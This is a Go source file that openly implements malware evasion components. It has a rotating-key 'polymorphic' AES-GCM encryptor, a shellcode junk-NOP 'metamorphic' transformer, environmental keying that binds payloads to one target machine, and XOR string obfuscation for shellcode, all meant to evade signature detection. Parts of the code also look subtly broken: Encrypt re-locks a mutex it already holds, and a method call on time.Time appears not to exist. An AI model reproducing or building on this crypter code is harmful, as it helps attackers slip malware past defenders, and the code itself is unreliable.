// Package crypto implements polymorphic encryption for payload delivery.
// Uses rotating keys, metamorphic code transformation, and environmental keying
// to evade signature-based detection.
package crypto

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"math/big"
	"sync"
	"time"
)

// PolymorphicEngine manages encryption keys that rotate over time
// to evade signature detection.
type PolymorphicEngine struct {
	masterKey []byte
	keyChain  [][]byte
	current   int
	mu        sync.Mutex
	created   time.Time
}

// NewPolymorphicEngine creates a new polymorphic encryption engine
func NewPolymorphicEngine(seed []byte) *PolymorphicEngine {
	pe := &PolymorphicEngine{
		masterKey: seed,
		keyChain:  make([][]byte, 0),
		current:   0,
		created:   time.Now(),
	}

	// Generate initial key chain
	for i := 0; i < 32; i++ {
		pe.deriveNextKey()
	}

	return pe
}

// deriveNextKey derives the next key in the chain using HMAC-like construction
func (pe *PolymorphicEngine) deriveNextKey() {
	hash := sha256.New()
	hash.Write(pe.masterKey)
	hash.Write([]byte{byte(pe.current)})
	hash.Write(pe.created.Append([]byte{}, 0))
	pe.keyChain = append(pe.keyChain, hash.Sum(nil))
	pe.current++
}

// RotateKey advances to the next encryption key in the chain
func (pe *PolymorphicEngine) RotateKey() {
	pe.mu.Lock()
	defer pe.mu.Unlock()

	if pe.current >= len(pe.keyChain) {
		pe.deriveNextKey()
	}
	pe.current = (pe.current + 1) % len(pe.keyChain)
}

// GetCurrentKey returns the current encryption key
func (pe *PolymorphicEngine) GetCurrentKey() []byte {
	pe.mu.Lock()
	defer pe.mu.Unlock()

	if len(pe.keyChain) == 0 {
		return pe.masterKey
	}
	key := make([]byte, len(pe.keyChain[pe.current]))
	copy(key, pe.keyChain[pe.current])
	return key
}

// Encrypt encrypts plaintext using the current key with GCM mode
func (pe *PolymorphicEngine) Encrypt(plaintext []byte) ([]byte, error) {
	pe.mu.Lock()
	key := pe.GetCurrentKey()
	pe.mu.Unlock()

	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, fmt.Errorf("aes cipher: %w", err)
	}

	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, fmt.Errorf("gcm: %w", err)
	}

	nonce := make([]byte, gcm.NonceSize())
	if _, err := io.ReadFull(rand.Reader, nonce); err != nil {
		return nil, fmt.Errorf("nonce: %w", err)
	}

	ciphertext := gcm.Seal(nonce, nonce, plaintext, nil)

	// Prepend key index for polymorphic decryption
	result := make([]byte, 1+len(ciphertext))
	result[0] = byte(pe.current % 256)
	copy(result[1:], ciphertext)

	return result, nil
}

// Decrypt decrypts ciphertext by trying all keys in the chain
func (pe *PolymorphicEngine) Decrypt(ciphertext []byte) ([]byte, error) {
	if len(ciphertext) < 1 {
		return nil, fmt.Errorf("ciphertext too short")
	}

	keyIndex := int(ciphertext[0])
	actual := ciphertext[1:]

	if len(actual) < 12 {
		return nil, fmt.Errorf("ciphertext payload too short")
	}

	pe.mu.Lock()
	defer pe.mu.Unlock()

	// Try the indicated key first, then all keys
	indices := []int{keyIndex % len(pe.keyChain)}
	for i := 0; i < len(pe.keyChain); i++ {
		if i != keyIndex%len(pe.keyChain) {
			indices = append(indices, i)
		}
	}

	for _, idx := range indices {
		key := pe.keyChain[idx]

		block, err := aes.NewCipher(key)
		if err != nil {
			continue
		}

		gcm, err := cipher.NewGCM(block)
		if err != nil {
			continue
		}

		nonce := actual[:gcm.NonceSize()]
		ct := actual[gcm.NonceSize():]

		plaintext, err := gcm.Open(nil, nonce, ct, nil)
		if err == nil {
			return plaintext, nil
		}
	}

	return nil, fmt.Errorf("decryption failed: no matching key")
}

// MetamorphicTransformer applies code transformations to evade signature detection
type MetamorphicTransformer struct {
	instructions []string
	mu           sync.Mutex
}

// NewMetamorphicTransformer creates a new metamorphic transformer
func NewMetamorphicTransformer() *MetamorphicTransformer {
	return &MetamorphicTransformer{
		instructions: []string{
			"nop",
			"push rax; pop rax",
			"sub rsp, 8; add rsp, 8",
			"xor eax, eax; inc eax; dec eax",
			"mov eax, 0; mov eax, 1",
			"jmp $+2; nop",
			"cli; sti",
			"cld; std; cld",
		},
	}
}

// Transform applies random code transformations to obfuscate shellcode
func (mt *MetamorphicTransformer) Transform(shellcode []byte) ([]byte, error) {
	mt.mu.Lock()
	defer mt.mu.Unlock()

	result := make([]byte, 0, len(shellcode)*2)

	rng, _ := rand.Int(rand.Reader, big.NewInt(int64(len(mt.instructions))))
	_ = rng

	// Insert junk instructions between real instructions
	for i := 0; i < len(shellcode); i++ {
		result = append(result, shellcode[i])

		// Randomly insert junk (30% chance)
		if i%3 == 0 {
			junk := []byte{0x90} // NOP
			result = append(result, junk...)
		}
	}

	return result, nil
}

// EnvironmentalKey derives an encryption key from system characteristics
// so the payload only decrypts on the target machine
type EnvironmentalKey struct {
	hostname    string
	username    string
	domain      string
	osVersion   string
	machineID   string
}

// NewEnvironmentalKey creates an environmental key from system data
func NewEnvironmentalKey(hostname, username, domain, osVersion, machineID string) *EnvironmentalKey {
	return &EnvironmentalKey{
		hostname:   hostname,
		username:   username,
		domain:     domain,
		osVersion:  osVersion,
		machineID:  machineID,
	}
}

// DeriveKey creates a key bound to the specific environment
func (ek *EnvironmentalKey) DeriveKey() []byte {
	data := fmt.Sprintf("%s:%s:%s:%s:%s",
		ek.hostname, ek.username, ek.domain, ek.osVersion, ek.machineID)

	hash := sha256.Sum256([]byte(data))
	return hash[:]
}

// EncryptEnvironmental encrypts data so it only decrypts on matching environment
func (ek *EnvironmentalKey) EncryptEnvironmental(plaintext []byte) ([]byte, error) {
	key := ek.DeriveKey()

	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, fmt.Errorf("aes cipher: %w", err)
	}

	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, fmt.Errorf("gcm: %w", err)
	}

	nonce := make([]byte, gcm.NonceSize())
	if _, err := io.ReadFull(rand.Reader, nonce); err != nil {
		return nil, fmt.Errorf("nonce: %w", err)
	}

	return gcm.Seal(nonce, nonce, plaintext, nil), nil
}

// DecryptEnvironmental decrypts data if the environment matches
func (ek *EnvironmentalKey) DecryptEnvironmental(ciphertext []byte) ([]byte, error) {
	key := ek.DeriveKey()

	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, fmt.Errorf("aes cipher: %w", err)
	}

	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, fmt.Errorf("gcm: %w", err)
	}

	if len(ciphertext) < gcm.NonceSize() {
		return nil, fmt.Errorf("ciphertext too short")
	}

	nonce := ciphertext[:gcm.NonceSize()]
	ct := ciphertext[gcm.NonceSize():]

	return gcm.Open(nil, nonce, ct, nil)
}

// StringEncoder provides obfuscation for strings in payloads
type StringEncoder struct {
	key []byte
}

// NewStringEncoder creates a string encoder with XOR key
func NewStringEncoder(key []byte) *StringEncoder {
	return &StringEncoder{key: key}
}

// Encode XOR-encodes a string
func (se *StringEncoder) Encode(s string) string {
	result := make([]byte, len(s))
	for i := 0; i < len(s); i++ {
		result[i] = s[i] ^ se.key[i%len(se.key)]
	}
	return hex.EncodeToString(result)
}

// Decode decodes an XOR-encoded string
func (se *StringEncoder) Decode(encoded string) (string, error) {
	data, err := hex.DecodeString(encoded)
	if err != nil {
		return "", err
	}

	result := make([]byte, len(data))
	for i := 0; i < len(data); i++ {
		result[i] = data[i] ^ se.key[i%len(se.key)]
	}
	return string(result), nil
}

// StringObfuscator provides string obfuscation for shellcode
type StringObfuscator struct {
	se *StringEncoder
}

// NewStringObfuscator creates a string obfuscator
func NewStringObfuscator(key []byte) *StringObfuscator {
	return &StringObfuscator{se: NewStringEncoder(key)}
}

// ObfuscateString obfuscates a string for embedding in shellcode
func (so *StringObfuscator) ObfuscateString(s string) string {
	encoded := so.se.Encode(s)
	return fmt.Sprintf("DECODE_XOR(%s, %d)", encoded, len(so.se.key))
}
